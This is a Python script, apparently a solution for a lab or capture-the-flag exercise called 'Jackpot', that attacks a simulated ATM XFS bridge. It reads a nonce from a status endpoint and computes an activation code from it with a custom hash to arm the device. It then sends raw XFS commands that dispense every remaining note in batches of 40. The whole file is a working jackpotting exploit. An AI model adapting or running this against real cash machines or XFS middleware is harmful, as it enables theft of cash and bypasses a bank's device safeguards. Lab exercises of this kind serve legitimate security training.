#!/usr/bin/env python3
"""Operate the simulated Jackpot XFS bridge in an authorized lab."""

import argparse
import json
import socket
import struct
import urllib.request


def read_exact(sock, length):
    data = bytearray()
    while len(data) < length:
        chunk = sock.recv(length - len(data))
        if not chunk:
            raise ConnectionError("XFS bridge closed the connection")
        data.extend(chunk)
    return bytes(data)


def receive(sock):
    size = struct.unpack(">H", read_exact(sock, 2))[0]
    return json.loads(read_exact(sock, size))


def command(sock, message_type, code, payload=b""):
    packet = struct.pack(">BIH", message_type, code, len(payload)) + payload
    sock.sendall(packet)
    reply = receive(sock)
    print(f"0x{code:04x}: {json.dumps(reply)}")
    if reply.get("rc") != "WFS_SUCCESS":
        raise RuntimeError(f"XFS command 0x{code:04x} failed: {reply}")
    return reply


def activation_code(nonce):
    mask = (1 << 64) - 1
    value = 0xCBF29CE484222325
    for byte in nonce.encode("ascii"):
        value = ((value ^ byte) * 0x100000001B3) & mask
    for byte in b"ENBANK":
        value = ((value ^ byte) * 0x100000001B3) & mask
        value ^= value >> 29
    return f"{value % 100000000:08d}"


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("host", help="Target IP from the Jackpot lab")
    args = parser.parse_args()
    with urllib.request.urlopen(f"http://{args.host}:8080/status", timeout=8) as res:
        status = json.load(res)
    print(f"Initial status: {json.dumps(status)}")
    with socket.create_connection((args.host, 9100), timeout=8) as sock:
        sock.settimeout(8)
        print(f"Bridge banner: {json.dumps(receive(sock))}")
        capabilities = command(sock, 1, 0x0304)
        print(f"Capabilities: {json.dumps(capabilities)}")
        if not status["armed"]:
            command(sock, 2, 0x04F0, activation_code(status["nonce"]).encode("ascii"))
        command(sock, 2, 0x04F1, b"0")
        while True:
            state = command(sock, 1, 0x0301)["status"]
            left = int(state["remaining_notes"])
            if left == 0:
                break
            command(sock, 2, 0x0401, str(min(left, 40)).encode("ascii"))
        print(f"Final reply: {json.dumps(command(sock, 2, 0x04FF))}")


if __name__ == "__main__":
    main()
